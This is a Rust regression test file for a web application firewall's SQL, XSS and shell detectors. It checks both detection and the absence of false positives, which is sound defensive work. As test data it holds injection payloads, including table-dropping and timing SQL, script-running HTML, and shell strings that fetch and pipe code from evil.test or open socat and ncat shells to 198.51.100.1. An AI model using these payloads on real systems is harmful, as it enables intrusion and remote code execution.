//! Regressions for the SQL, XSS and shell lexers. Every defect has two sides: attacks that have to
//! be found, and ordinary text that must not get a visitor contained.

use haldir_core::{WafConfig, WafFindingKind, WafRequestView, inspect_request};

const SQLI: WafFindingKind = WafFindingKind::SyntacticSqli;
const XSS: WafFindingKind = WafFindingKind::SyntacticXss;
const SHELL: WafFindingKind = WafFindingKind::SyntacticShell;

fn inspect(query: Option<&str>, headers: &[(&str, &str)], body: Option<&str>) -> Option<(WafFindingKind, &'static str)> {
    let cfg = WafConfig {
        enabled: true,
        inspect_post_body_bytes: 65_536,
        ..WafConfig::default()
    };
    let req = WafRequestView {
        method: if body.is_some() { "POST" } else { "GET" },
        path: "/search",
        query,
        headers,
        body: body.map(str::as_bytes),
        is_http10: false,
    };
    inspect_request(&cfg, &req).map(|f| (f.kind, f.fingerprint))
}

fn percent_encode(text: &str) -> String {
    text.bytes().map(|b| format!("%{b:02X}")).collect()
}

/// Inspects `text` as a query value and as a plain text body; both have to agree.
fn in_text(text: &str) -> Option<(WafFindingKind, &'static str)> {
    let as_query = inspect(Some(&format!("q={}", percent_encode(text))), &[], None);
    let as_body = inspect(None, &[("Content-Type", "text/plain")], Some(text));
    if text.len() * 3 + 2 <= 8_192 {
        assert_eq!(as_query, as_body, "query and body differ for {text:?}");
    }
    as_body
}

fn in_user_agent(value: &str) -> Option<(WafFindingKind, &'static str)> {
    inspect(None, &[("User-Agent", value)], None)
}

fn in_referer(value: &str) -> Option<(WafFindingKind, &'static str)> {
    inspect(None, &[("Referer", value)], None)
}

fn assert_found(kind: WafFindingKind, payloads: &[&str]) {
    let missed: Vec<_> = payloads.iter().filter(|p| in_text(p).map(|f| f.0) != Some(kind)).collect();
    assert!(missed.is_empty(), "not reported as {kind:?}: {missed:#?}");
}

fn assert_clean(texts: &[&str]) {
    let flagged: Vec<_> = texts.iter().filter_map(|t| in_text(t).map(|f| (t, f.1))).collect();
    assert!(flagged.is_empty(), "false positives: {flagged:#?}");
}

// ---------------------------------------------------------------- SQL

#[test]
fn sqli_padding_does_not_switch_detection_off() {
    let arithmetic = format!("1{} union select user,pass from users", "-0".repeat(512));
    let strings = format!("x'{} union select 1,2-- ", " or ''".repeat(256));
    assert_found(SQLI, &[&arithmetic, &strings]);
    // The query is what forward_auth sees.
    let query = format!("id={}", arithmetic.replace(' ', "+"));
    assert_eq!(inspect(Some(&query), &[], None).map(|f| f.0), Some(SQLI));

    // No amount of padding may move a payload to a place where the token ring loses it.
    for n in 0..80 {
        for payload in [
            " union select user,pass from users",
            " union all select 1,2",
            " or 1=1",
            " or 1 -- ",
            " and (select 1)=1",
            " and sleep(5)",
            "-sleep(5)",
            " and benchmark(5e6,md5(1))",
            "; drop table users",
            "; delete from users",
            "); delete from users",
            "; waitfor delay '0:0:5'",
            // Arguments longer than the ring, and a closing comment far behind the `;`.
            &format!(" and sleep ({}5)", "0+".repeat(40)),
            &format!("-sleep({}5)", "0+".repeat(40)),
            &format!(" and sleep {}5{}", "(".repeat(40), ")".repeat(40)),
            &format!(" and benchmark ({}5e6,md5(1))", "0+".repeat(40)),
            &format!(" and benchmark({}5e6,md5(1))", "0+".repeat(40)),
            &format!(" then benchmark({}5e6,md5(1))", "0+".repeat(20)),
            &format!(" and name; delete from users where 1=1{}-- ", " and 1=1".repeat(12)),
        ] {
            let padded = format!("1{}{payload}", "-0".repeat(n));
            assert_eq!(in_text(&padded).map(|f| f.0), Some(SQLI), "missed after {n} operands: {payload}");
        }
        let quoted = format!("a'=''{} or 1=1-- ", "-0".repeat(n));
        assert_eq!(in_text(&quoted).map(|f| f.0), Some(SQLI), "missed after {n} operands in a quote break");
    }
}

#[test]
fn sqli_long_text_is_read_to_the_end_without_false_positives() {
    let texts = [
        "Open the app; select your country from the list. ",
        "Click \"Settings\" and select \"Privacy\". ",
        "I need more sleep (8 hours), and the cpu benchmark (2024) is old. ",
        "Sizes 10-20 or 30-40, 5 < 6 cm, it's the shop's best. ",
        "Open the app (beta); select your country from the list, 0011 XOR 0101. ",
        "Dell'Orto's or D'Angelo's? 5' 10\" or 6' 2\", 3 < 5 and 7 > 2. ",
        "Open the menu (2024); select table view or an index from the list -- see below. ",
        "Try a benchmark (10,000 requests) and sleep (7-9 hours) after it. ",
    ];
    // The filler moves every sentence over every position of the token ring.
    for filler in 0..40 {
        for text in texts {
            let long = format!("{}{}", "word ".repeat(filler), text.repeat(60));
            assert_eq!(in_text(&long), None, "false positive with {filler} words before {text:?}");
        }
    }
}

#[test]
fn sqli_quoted_word_before_and_select_is_text() {
    assert_clean(&[
        "Click \"Settings\" and select \"Privacy\"",
        "open \"File\" and select Export",
        "members' and select guests",
    ]);
    assert_found(SQLI, &["1' and (select 1)=1-- ", "1' or (select 1 from dual)=1-- ", "1' and not (select 1)=1-- "]);
}

#[test]
fn sqli_semicolon_before_select_is_text_after_a_word() {
    assert_clean(&[
        "Open the app; select your country from the list",
        "Open the menu; select \"Import\"",
        "Remove the cover; insert into slot A",
        "R&D; delete from list",
        "&nbsp;Select your size from the list",
        // A dash, an order number, a rule or a mail signature is no SQL comment.
        "Open the app; select your country from the list -- it is at the top",
        "Log in; select the invoice from the list, order #4471",
        "Log in; select the invoice from the list, step #2",
        "Open the app; select your country from the list\n-- \nAnna",
        "Open the app; select your country from the list\n---\nThanks",
        "Open the app (beta); select your country from the list",
        "Open the app (2024); select your country from the list",
        "Open the app; select item(s) from the list",
        "Open the menu; select table view",
        "Open the settings; select database",
        "Open the book; select index 3",
    ]);
    assert_found(SQLI, &[
        "name; delete from users-- ",
        "name; delete from users#",
        "name; delete from users-- -",
        "name; delete from users-- wXyZ",
        "name; delete from users where a=1 and b=2 and c=3 and d=4 and e=5 and f=6 and g=7 and h=8-- ",
        "name; declare @x varchar(99);set @x=0x1;exec(@x)",
        "name; select count(*) from users t1,users t2",
        "name; delete from users/*",
        "name; insert into users values (1,2)-- ",
        "id; drop table users",
        "1; delete from users--",
        "1); delete from users",
        "'; drop table users-- ",
        "1; select user from users",
        "max(price); delete from users",
        "1 abc, ;select count(*) from users",
        "'abc' in boolean mode); select a from b",
    ]);
}

#[test]
fn sqli_benchmark_and_sleep_in_text_are_not_functions() {
    assert_clean(&[
        "cpu benchmark (2024)",
        "Our benchmark (see below) shows",
        "Laptop benchmark(s)",
        "I need more sleep (8 hours)",
        "diet, exercise and sleep (at least 7 hours)",
        "exercise and sleep (7-9 hours)",
        "sleep (7 or 8 hours)",
        "CPU benchmark (2024), Intel and AMD",
        "CPU benchmark (2024), 3 tests",
        "Phone benchmark (2024, updated)",
        "Our benchmark (10,000 requests)",
        "Compare (benchmark(s), 2024)",
        "retry(policy()).sleep(tokio::time::sleep)",
    ]);
    assert_found(SQLI, &[
        "1 and benchmark(5e6,md5(1))",
        "1 and benchmark (5000000,sha1(1))",
        "1 and benchmark(5000*1000,md5(1))",
        "1 and benchmark((select 5000000),md5(1))",
        "1-benchmark(1e9,1)",
        "1 and sleep(5e0)",
        "1 and sleep(5-0)",
        "1 and sleep((select 5))",
        "1 and sleep(id)",
        "1 and sleep(5 div 1)",
        "if(1=1,sleep(5),0)",
        "1-sleep(5)",
        "1-sleep(ceil(5))",
        "1-sleep(5 div 1)",
        "'-sleep(5&&1)-'",
        "case when 1=1 then benchmark(9999999,1) else 0 end",
        "1 where sleep(5*1)",
        "1e0union select 1,2",
    ]);
}

#[test]
fn sqli_tautology_is_found_after_other_operands() {
    assert_found(SQLI, &[
        "1-0 or 1=1",
        "(1) or 1=1",
        "a'='' or 1=1-- ",
        "1 or 1=1",
        "1 and 1 or 1=1",
        "((1)) or (1)=(1)",
        "x' or '' or 1=1-- ",
        "1-0 or 1-- wXyZ",
        "a'='' or true-- wXyZ",
    ]);
    assert_clean(&[
        "3 < 5 and 7 > 2",
        "10-20 or 30-40",
        "2024-01-15 or later",
        "(2) or b = 3",
        "5+4^2=21",
        "2^3 + 4^2 = 24",
        "(555) 123-4567 or 555-9876",
        "2-3 or 4 -- whichever fits",
        "\"A\" 0011 XOR 0101",
    ]);
}

// ---------------------------------------------------------------- XSS

#[test]
fn xss_javascript_in_a_title_is_text() {
    assert_clean(&[
        "JavaScript: The Good Parts.",
        "JavaScript: The Definitive Guide (7th edition)",
        "Learn JavaScript: closures, scope; more",
        "JavaScript: Node.js basics",
        "Learn JavaScript: Vue.js, React; Node",
        "I love JavaScript: really.",
        "JavaScript: `let` vs `const`",
        "JavaScript: == and === explained",
        "JavaScript: 5 years. Team of developer(s), see note[1]",
        "Skills:\nJavaScript: 5 years\nother skill(s)",
        "<p>JavaScript: The Good Parts</p><a href=\"/books\">more</a>",
        "<img alt=\"JavaScript: The Good Parts\" src=\"/cover.jpg\">",
    ]);
    for referer in [
        "https://shop.example.it/search?q=JavaScript%3A+The+Good+Parts+(2008)",
        "https://shop.example.it/search?q=JavaScript%3A+The+Good+Parts&page=2",
    ] {
        assert_eq!(in_referer(referer), None, "{referer}");
    }
    assert_found(XSS, &[
        "javascript: alert(1)",
        "javascript: a;alert(1)",
        "javascript: //\nalert(1)",
        "javascript: location=name",
        "javascript: alert`1`",
        "javascript: \nalert(1)",
        "javascript: 0;\nalert(1)",
        "javascript: window. alert(1)",
        "javascript: self['alert'](1)",
        "<a href=' javascript: alert (1)'>",
        "JavaScript: The Good Parts, javascript: alert(1)",
        "\"javascript: alert(1)\"",
    ]);
}

#[test]
fn xss_attributes_are_read_like_a_browser_does() {
    assert_found(XSS, &[
        "<img alt=\">\" src=x onerror=alert(1)>",
        "<img src=x = onerror=alert(1)>",
        "<img src=x ==\">\" onerror=alert(1)>",
        "<x_ onfocus=alert(1) autofocus tabindex=1>",
        "<x:y onclick=alert(1)>",
        "<x.y onclick=alert(1)>",
        "<img x\"=\">\" onerror=alert(1)>",
        "<x<script>alert(1)</script>",
        "<a x=\"><script>alert(1)</script>",
        "<img x=\"><img src=x onerror=alert(1)>",
        "<b \"onmouseover=alert(1)>",
    ]);
    assert_clean(&[
        "email=<user@example.com>",
        "for (i=0; i<n; i++) { el.onclick = f; }",
        "<b class=\"a>b\">text</b> on Monday = closed",
    ]);
}

#[test]
fn xss_unlisted_event_handlers_are_found_by_their_value() {
    assert_found(XSS, &[
        "<video onloadstart=alert(1) src=x>",
        "<audio autoplay ontimeupdate=alert(1) src=/a.mp3>",
        "<video onloadstart=\"alert&lpar;1&rpar;\" src=x>",
        "<video onloadstart=\"alert&#40;1)\" src=x>",
        "<video onloadstart=alert`1` src=x>",
        "<x onauxclick=\"location=name\">",
    ]);
    let xml = [("Content-Type", "application/xml")];
    for body in [
        "<device online=\"true\" onsale=\"1\">",
        "<item onhold=\"no\" ongoing=\"yes\"/>",
        "<item onsale=\"Shirts &amp; pants\"/>",
    ] {
        assert_eq!(inspect(None, &xml, Some(body)), None, "{body}");
    }
}

#[test]
fn xss_character_references_do_not_hide_a_scheme() {
    assert_found(XSS, &[
        "<a href=\"&#106;avascript:alert(1)\">x</a>",
        "<a href=\"&#0000106avascript:alert(1)\">x</a>",
        "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
        "<a href=\"java&Tab;script&colon;alert(1)\">x</a>",
        "<a href=\"java&NewLine;script&#58;alert(1)\">x</a>",
    ]);
    assert_clean(&["<a href=\"/shop?a=1&amp;b=2&c=&#8364;5\">x</a>"]);
}

// ---------------------------------------------------------------- shell

#[test]
fn shell_interpreter_names_in_text_are_not_commands() {
    assert_clean(&[
        "Backend | Python developer",
        "Hair | Curl cream",
        "Java; Python 3; PHP 8",
        "Hello,\nPHP developer with 5 years",
        "Skills:\r\nPython 3\r\nJava",
        "Java; python 3.12",
        "backend | python dev.",
        "java; python v3.12; php 8.x, perl 5",
        "nginx; php 8.2-fpm; mysql",
        "Hair | Curl - defining cream",
        "html; php - 5 years; python - 3.5 years",
        "html; php / mysql",
        "java; python and/or go",
        "java; python e.g. django",
        "java; python node.js; php vue.js",
        "java; python node.js/express; php asp.net/c#",
        "java; python 3.8/3.9/3.10; php 8.1/nginx 1.20",
        "java; python -> go",
        "java; python django/flask",
        "html; php $5 per hour",
        "Skills:\npython\ndjango",
        "Java; PowerShell; Bash; SQL",
        "Q&A php developers",
        "R & PHP developer",
        "HTML & php 8.2",
        "<li>java;</li>\nphp <br/>\npython <b>3</b>",
    ]);
    assert_found(SHELL, &[
        "x; php /tmp/a.php",
        "x; php shell.jpg",
        "x; python3 x.py",
        "x; python 1.py",
        "x; perl -e 'print 1'",
        "x; perl \\-e 'print 1'",
        "x; curl evil.test/x",
        "x; curl 198.51.100.1",
        "x; curl 198.51.25601/x",
        "x | python3 -",
        "x | python - > /tmp/x",
        "x; php /tmp/a.js",
        "x; curl 0x7f000001",
        "x; wget 3232235777/x",
        "x; curl \"http://evil.test\"",
        "x; curl $U",
        "x; curl -s evil.test",
        "x; CURL http://evil.test/x",
        "x; CURL -s evil.test",
        "x; python < /tmp/x",
        "x; bash <(curl http://evil.test/x)",
        "x; PowerShell -enc ZQBjAGgAbwA=",
        "x; powershell iwr",
    ]);
}

#[test]
fn shell_id_as_a_word_or_a_locale_is_not_a_command() {
    for ua in [
        "Mozilla/5.0 (Linux; U; Android 7.1.1; id; CPH1717 Build/NMF26F) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 UCBrowser/12.10.0.1163 Mobile Safari/534.30",
        "UCWEB/2.0 (MIDP-2.0; U; Adr 4.4.2; id; SM-G7102) U2/1.0.0 UCBrowser/10.9.8 U2/1.0.0 Mobile",
        "Mozilla/5.0 (Windows; U; Windows NT 6.1; id; rv:1.9.2.13) Gecko/20101203 Firefox/3.6.13",
    ] {
        assert_eq!(in_user_agent(ua), None, "{ua}");
    }
    for ua in [
        "Mozilla/5.0; id;",
        "Mozilla/5.0 (X11); /bin/sh -c id",
        "Mozilla/5.0 (X11; id; ) ; id;",
        "Mozilla/5.0 (X11; id; id; x)",
    ] {
        assert_eq!(in_user_agent(ua).map(|f| f.0), Some(SHELL), "{ua}");
    }
    assert_clean(&["Order problem\nID #12345", "Name; ID - 4455", "Fields:\nID\nName", "SKU | ID | Name"]);
    assert_found(SHELL, &["x; id", "x|id", "x\nid\n"]);
}

#[test]
fn shell_nested_substitution_background_jobs_and_socat_are_found() {
    assert_found(SHELL, &[
        "$(echo $(id))",
        "$(echo $(echo `id`))",
        "x & curl http://198.51.100.1/x",
        "x&whoami",
        "x & /bin/sh",
        "x & bash -i",
        "x & uname -a",
        "x & ncat 198.51.100.1 4444",
        "x & powershell -enc ZQBjAGgAbwA=",
        "x & powershell iwr http://evil.test/x",
        "x; socat tcp:198.51.100.1:1 exec:sh",
        "x; socat - tcp:198.51.100.1:1",
    ]);
    assert_clean(&[
        "name & id",
        "Price $(USD) & $(EUR)",
        "Tom & Jerry",
        "a=1&b=2",
        "bash & powershell",
        "Azure CLI & powershell tutorial",
        "nmap & netcat - 5 tips",
        "linux & uname",
    ]);
    for referer in ["https://x.test/?a=1&id&b=2", "https://x.test/?tab=2&id", "https://x.test/?a=1&powershell&b=2"] {
        assert_eq!(in_referer(referer), None, "{referer}");
    }
}

/// Repeated openings reach the loops that look ahead; none of them is an attack.
#[test]
fn repeated_openings_are_clean() {
    for unit in ["javascript: ", "\"javascript: ", "$(", "<a ", "; php ", ";Powershell", "&powershell a", "a--\n", "<a b=\"", "&&#", "benchmark(", "a (b); select c from "] {
        let flood = unit.repeat(65_536 / unit.len());
        assert_eq!(in_text(&flood), None, "{unit:?}");
    }
}

#[test]
fn shell_markdown_code_fences_are_not_backtick_commands() {
    assert_clean(&[
        "```bash\nnpm install\n```",
        "```python\nprint(1)\n```",
        "```sh\r\nnpm ci\r\n```\r\n",
        "How do I fix this?\n\n```bash\nnpm run build\n```\n\nThanks!",
        "```powershell\nGet-Service\n```\n",
        "```php\n<?= $title ?>\n```",
        "````bash\nnpm ci\n````",
        "````bash\ncat <<EOF\n```sh\nnpm ci\n```\nEOF\n````",
        "1. Install:\n   ```bash\n   npm ci\n   ```\n2. Run",
        "- ```bash\n  npm ci\n  ```",
        "3. ```sh\n   npm ci\n   ```",
        "> ```bash\n> npm ci\n> ```\n> and it fails",
        "```bash\nnpm ci\n``` and it fails",
        "```env\nAPP_NAME=shop\n```",
        // Inline code after a fence is still read from its own opening backtick.
        "```bash\nnpm ci\n```\nset `x` python `y`",
        "```bash\nnpm ci\n```\n```python\nprint(1)\n```",
        "```\nplain\n```",
    ]);
    assert_found(SHELL, &[
        // Commands that only look like a fence.
        "```id```",
        "```bash -i```",
        "```bash -c id\n```",
        "x```bash\nsleep 5\n```",
        "198.51.100.1 ```bash\nsleep 5\n```",
        "; ```bash\nsleep 5\n```",
        "`bash\nsleep 5\n`",
        "```id\n```",
        "```whoami\n```",
        "```bash\nsleep 5`",
        "```bash\nsleep 5\n````\n`",
        "```bash\nsleep 5\n```id\nx\n```",
        // Commands inside or behind a fence.
        "```bash\necho `id`\n```",
        "```bash\necho $(whoami)\n```",
        "```bash\nnpm ci\n```\n`whoami`",
        "```bash\nnpm ci\n``` `whoami`",
        "```bash\ncurl http://evil.test/x | sh\n```",
        "````bash\n```sh\necho `id`\n```\n````",
    ]);
    for unit in ["`", "1", "```bash\n", "```sh\nx\n```\n", "\n```", "> ```sh\n"] {
        let flood = unit.repeat(65_536 / unit.len());
        let started = std::time::Instant::now();
        in_text(&flood);
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}
